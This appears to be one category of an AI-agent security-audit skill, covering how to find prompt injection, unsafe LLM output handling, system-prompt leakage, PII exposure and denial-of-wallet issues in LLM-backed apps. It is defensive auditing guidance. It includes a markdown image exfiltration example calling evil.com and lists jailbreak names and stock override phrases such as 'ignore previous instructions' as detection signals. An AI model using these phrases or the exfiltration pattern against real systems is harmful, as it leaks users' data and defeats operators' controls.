## CATEGORY 15: AI API Security
> Type: sink-pattern · Groups: modern-stack · CWE: CWE-1427

> **OWASP references:** LLM01 (Prompt Injection), LLM02 (Sensitive Information Disclosure), LLM05 (Improper Output Handling), LLM07 (System Prompt Leakage), LLM10 (Unbounded Consumption).
>
> **Scope — this category owns the LLM-API boundary.** Direct prompt injection at the chat input, improper output handling, system-prompt leakage, PII in prompts, RAG tenancy, and cost/consumption controls. Category 46 was merged into this one.
>
> **Cross-reference:** A model behind a phone number, SIP trunk, or realtime speech session is a voice agent, and injection through transcribed speech, caller metadata, or records read mid-call is judged on the call path — hand off by calling the Skill tool with "snitch-voice". Category 3 (Hardcoded Secrets) covers key exposure in general. Category 68 (Agent & Indirect Prompt Injection) owns indirect injection through retrieval and tool output, and the agent tool surface (excessive agency, human-in-the-loop, tool-call caps). Category 45 (AI Tool Supply Chain) owns MCP servers, skills, and plugins as supply chain. Report those findings under their owning category, not here.

**Data flow tracing required (SKILL.md Rule 7).** Two traces apply. (1) Prompt injection: trace user / external / retrieved content to the prompt — content reaching the `system` role or concatenated into instructions is a finding; content confined to a `user`-role message with structural separation is a Pass. (2) Improper output handling: treat the model's own output as tainted and trace it forward — output reaching SQL, shell, `eval` / `Function`, raw HTML, or a redirect without escaping or validation is a finding; output used only as escaped display text is a Pass. Un-traceable sources downgrade to Low confidence + `needs human verification`.

### Detection
- AI SDK imports — npm and PyPI names are mixed below; match either. `openai`, `@anthropic-ai/sdk` (npm) / `anthropic` (PyPI), `ai`, `@ai-sdk/openai`, `@ai-sdk/anthropic`, `@langchain/core`, `langchain`, `llamaindex` (npm) / `llama-index` (PyPI), `@google/genai` (npm) / `google-genai` (PyPI), `cohere-ai` (npm) / `cohere` (PyPI)
- Superseded Google SDKs still widely deployed — keep matching them: `@google/generative-ai` (npm) and `google-generativeai` (PyPI). Both are deprecated in favour of the `genai` packages; their own package metadata says so
- Environment variables: `OPENAI_API_KEY`, `ANTHROPIC_API_KEY`, `GOOGLE_AI_API_KEY`, `GEMINI_API_KEY`, `COHERE_API_KEY`
- Agent/tool frameworks (`@anthropic-ai/claude-agent-sdk`, `@openai/agents`, `pydantic-ai`, `autogen`, `crewai`, `langchain/agents`) and MCP SDKs (`@modelcontextprotocol/sdk` / `mcp`) detect this category's *sibling* scope — the tool surface is Category 68 and the server/plugin supply chain is Category 45. Note the detection and route it there
- RAG patterns: vector store imports (`@pinecone-database/pinecone`, `chromadb`, `weaviate-client`, `@qdrant/js-client-rest`, `pgvector`)
- Chat/conversation handlers with message history accumulation

### What to Search For

**Prompt injection (direct):**
- User input concatenated or interpolated into prompt strings without structural separation
- Template literals building prompts: `` `You are a helper. User says: ${userInput}` ``
- System prompts that contain secrets, API keys, internal URLs, or authorization logic
- Reliance on "never reveal your instructions" as a security control

**Prompt injection (indirect)** — owned by Category 68. When external content (scraped pages, uploaded files, database rows, emails), retrieved RAG chunks, or tool results reach the prompt, scan Category 68 and report the finding there.

**Multi-turn jailbreaks (Crescendo, Many-Shot, Skeleton Key, Bad Likert Judge):**
- Full conversation history passed to the model without per-turn content filtering
- No limit on conversation length or context window usage
- No monitoring for escalation patterns across turns
- Chat handlers that blindly accumulate messages: `messages = [...history, newMessage]`

**Persona-override / identity jailbreaks (DAN, ENI-class, "no restrictions" attacks):**
- System prompt is the sole scope enforcement mechanism — no separate server-side gate before the LLM call
- No pre-model input classifier: user messages arrive at the expensive LLM without a topic or intent check
- No abuse log: blocked or suspicious requests are not recorded, leaving no forensic trail after an incident

**Improper output handling (LLM-to-app injection):**
- LLM output used in SQL queries, shell commands, `eval()`, or `Function()` calls
- LLM output rendered as raw HTML/markdown without sanitization (XSS via AI output)
- LLM-generated code executed without sandboxing
- Text-to-SQL or natural-language-to-query patterns where output is executed directly

**Data exfiltration via output:**
- LLM output rendered as markdown with support for external images (markdown image injection: `![](https://evil.com/steal?data=SECRET)`)
- No CSP restricting image sources in chat UI
- No URL allowlisting on rendered LLM content

**Excessive agency / over-permissioned agents** — owned by Category 68. Tool permission scope, human-in-the-loop confirmation, shell tools on an agent, and agent-loop caps belong there.

**Sensitive data in prompts:**
- User PII (names, emails, medical data) included in prompts sent to external LLM APIs
- Full prompt/completion pairs logged to files, databases, or third-party services without redaction
- Conversation history stored in plaintext

**Unbounded consumption / denial of wallet:**
- No `max_tokens` on API calls
- No per-user rate limiting on AI endpoints
- No per-user or per-session token budget
- No timeout on LLM API calls (agent-loop iteration caps are Category 68)

**RAG tenancy:**
- No per-user isolation of vector store data (user A can retrieve user B's documents)
- No access-control metadata on vector queries
- (Poisoning of the index itself — untrusted content indexed and later read back as instructions — is Category 68.)

**MCP / tool supply chain** — owned by Category 45. Unpinned or unvetted MCP server packages, tool-description poisoning, and multi-server isolation belong there.

### Actually Vulnerable

#### Critical
- AI API key (`sk-*`, `sk-ant-*`) in client-side code, `NEXT_PUBLIC_*` variables, or frontend bundles
- LLM output passed directly to `eval()`, `exec()`, `Function()`, shell execution, or raw SQL execution without parameterization
- LLM output used as a filesystem path (`fs.writeFile(aiPath, …)`) or as the target of `res.redirect()` with no allowlist or path validation
- No expiration or budget cap on API key — a leaked key has unlimited spend. This is a provider-console setting: report it only on evidence in the repository (a provisioning script, infrastructure resource or runbook that creates the key or project with no limit). When the repository cannot show the setting either way, record a Skip that names the setting to check, not a Finding
- User input concatenated directly into system prompt that contains API keys, database URLs, or authorization rules

#### High
- Direct prompt injection: user input interpolated into prompts with no structural boundary or content filtering
- Full conversation history sent to model with no per-turn safety re-evaluation (vulnerable to Crescendo, Many-Shot, Skeleton Key jailbreaks)
- No pre-model input gate on public chat endpoints — scope enforcement relies entirely on system-prompt prose, which persona-override jailbreaks (DAN, ENI-class) are specifically designed to bypass
- LLM output rendered as markdown/HTML without sanitization — enables XSS and markdown image exfiltration
- No rate limiting on AI endpoints (denial-of-wallet — attacker can burn through your API budget)
- No `max_tokens` set on any API call (single request can generate maximum-length response at full cost)
- System prompt contains secrets, internal URLs, or authorization logic (extractable via prompt leakage techniques)
- System prompt returned in an API response body or error message — full instruction extraction
- LLM output inserted into an email, notification, or other outbound message template without validation
- User PII sent to external LLM API with no redaction and no data processing agreement
- RAG pipeline with no per-user isolation — any user can retrieve any document

#### Medium
- Prompt/completion pairs logged to console, files, or third-party observability tools (Langfuse, LangSmith, Helicone) without PII redaction
- Raw API error messages exposed to users (may leak model config, internal URLs, or prompt fragments)
- AI API keys in `.env` files that are not in `.gitignore` (may end up in git history)
- No abuse log on AI chat endpoints: blocked requests, jailbreak-gate hits, and rate-limit trips are not recorded — when an incident occurs there is no forensic trail to reconstruct what happened or how many times it was attempted

### NOT Vulnerable
- API keys in server-only code loaded from environment variables, never exposed to the client
- User input passed as a separate `user` role message with clear structural separation from the system prompt
- LLM output treated as untrusted: HTML-escaped before rendering, parameterized before SQL, never passed to eval/exec
- Per-turn content filtering on both input and output in chat applications
- Pre-model input gate (synchronous regex or cheap fast-model classifier) validates topic/intent before the primary LLM is invoked — system prompt is not the sole scope enforcer
- Incoming user messages scanned for persona-override signals (e.g. "you are now", "act as", "no restrictions", "no boundaries", "pretend you are", "your true name is", "forget your instructions" — an illustrative subset of the What-to-Search-For list) before the LLM call; matches return a canned refusal without touching the expensive model
- No jailbreak-pattern scan, but user input stays in a `user`-role message behind a pre-model gate or moderation call — Pass. Absence of a pattern list is not a finding on its own
- Any input length cap proportionate to the endpoint's purpose — Pass, whatever the number. A cap above 8 000 chars is not a finding; pasted logs, documents, and code make large inputs routine. Only an endpoint with no cap at all, or one absurdly larger than its stated purpose, is worth an advisory note
- Blocked/suspicious requests written to an abuse log (IP, user ID, timestamp, matched pattern) for incident response
- Conversation length bounded with sliding window or summarization
- PII redacted before prompt assembly; logging excludes or redacts prompt content
- `max_tokens` set on all API calls; per-user rate limits enforced; API spend alerts configured
- RAG with per-user namespaces and access control metadata on vector queries
- System prompt stored server-side only and containing no secrets — authorization enforced at the application layer
- Strict CSP blocking external image sources in chat UI (prevents markdown exfiltration)

### Context Check
1. Is the AI endpoint server-only or reachable from client code?
2. Is user input structurally separated from system instructions (separate message roles), or concatenated into a single string?
3. Does the app filter or validate LLM output before using it in downstream operations (SQL, HTML, shell, file paths)?
4. For chat apps: is conversation history re-evaluated for safety on each turn, or passed through blindly?
5. Does the app render LLM output as markdown/HTML? If so, are external images blocked?
6. Is user PII included in prompts? Are prompts/completions logged?
7. Are there cost controls: `max_tokens`, rate limits, per-user budgets?
8. For RAG apps: is the vector store per-user, or shared, and do queries carry access-control metadata?
9. Is there a pre-model input gate (synchronous regex or cheap classifier) that checks topic/intent before invoking the primary LLM, or is scope enforcement delegated entirely to the system prompt?
10. Does the application scan incoming user messages for persona-override or jailbreak-pattern signals before the LLM call?
11. Are blocked or suspicious requests logged (IP, user ID, timestamp, matched pattern) for incident response?

### Evidence Chain
- Sink or exposure file:line (the prompt-assembly call, the LLM-output consumer — SQL/shell/eval/HTML render — the key reference, or the missing-control config)
- For prompt injection: the traced path from the user/external/retrieved source into the prompt, showing which message role or string position it lands in
- For improper output handling: the traced path from the model response forward to the downstream sink, hop by hop
- Sanitizers/gates checked and found absent (structural role separation, output escaping/parameterization, pre-model input gate, `max_tokens`/rate limits)
- Source classification: direct user input, external/retrieved content (RAG, scraped, uploaded), or model output treated as tainted

### Severity

The Critical, High and Medium lists under Actually Vulnerable are this category's tiers. They are
final: do not apply the adjustments in `references/standards-table.md` on top of them. When the
quoted evidence meets items in more than one list, the Finding takes the highest. The rows below
settle the cases where the lists overlap. Use the first row that the quoted evidence meets.

| Evidence | Severity |
|---|---|
| Request input reaches the `system` role or an instruction string, and that prompt holds a key, a database URL or an authorization rule | **Critical**. One Finding, not one for the injection and one for what the prompt holds |
| Request input reaches the `system` role or an instruction string, and the prompt holds none of those | **High** |
| A system prompt holds a secret, an internal URL or authorization logic, and no request input reaches it | **High** |
| Model output reaches `eval`, `exec`, `Function`, a shell, a raw SQL call, a filesystem path or a redirect target with no validation | **Critical**, whether or not the endpoint needs a session |
| Model output rendered as HTML or markdown with no sanitizer, or placed in an outbound message with no validation | **High** |
| An AI key in a `.env` file that `.gitignore` does not cover, with no copy in client code | **Medium** |

- The session a caller needs does not change a tier in this category. It belongs in the impact
  statement.
- An item under "Advisory notes" is not a Finding and has no tier.
- An untraced source or output consumer lowers confidence, not severity.

### Confidence Scoring
- **High**: Complete trace — user or retrieved content concatenated into system-role instructions, or model output reaching eval/exec/raw SQL/unsanitized HTML with no intervening control; or an `sk-*` / `sk-ant-*` key in demonstrably client-shipped code.
- **Medium**: Pattern present but trace partial — prompt built from variables whose upstream source wasn't fully resolved, output sanitization may occur in a rendering layer not audited, or cost/rate controls may exist at the infrastructure level.
- **Low**: AI SDK usage detected but prompt sources or output consumers are un-traceable within the audited files — tag `needs human verification`.

### Files to Check
- Also search relevant source across present ecosystems: `**/*.{py,go,rb,java,kt,php,cs,rs}` and their service/config/template directories; verify by content when filenames differ.
- `**/ai/**`, `**/chat/**`, `**/llm/**`, `**/rag/**`
- `**/openai*.{ts,js}`, `**/anthropic*.{ts,js}`, `**/completion*.{ts,js}`
- `pages/api/ai*`, `pages/api/chat*`, `app/api/ai*`, `app/api/chat*`
- `**/prompts/**`, `**/prompt*.ts`, `**/system-prompt*` (system-prompt construction and storage)
- `**/embed*.{ts,js}`, `**/vector*.{ts,js}` (RAG pipelines)
- `.env*`, `**/config/**`

### Advisory notes (not Findings without attacker impact)
- No jailbreak-pattern detection on incoming user text: signals like "you are now", "act as", "forget your instructions", "from now on you are", "no restrictions", "no boundaries", "pretend you are", "your true name is", "ignore previous instructions" reach the model unchecked. The list is illustrative, never exhaustive. Advisory only — a pattern list is defense-in-depth and is bypassed by paraphrase; never report it as the missing control. Where a public chat endpoint has no pre-model gate at all, report that (High above) instead
- No input length cap at all, or a cap wildly disproportionate to the endpoint's stated purpose (a subject-line field accepting unbounded text; context-window stuffing). Advisory only — do not flag on an absolute character threshold; large pasted inputs are routine
- No timeout configured on LLM API calls, and no fallback path when the API returns an error or an unexpected shape
- System prompt relies on "never reveal these instructions" as a security mechanism (trivially bypassed)
- No relevance score threshold on RAG retrieval (low-quality matches included in context)
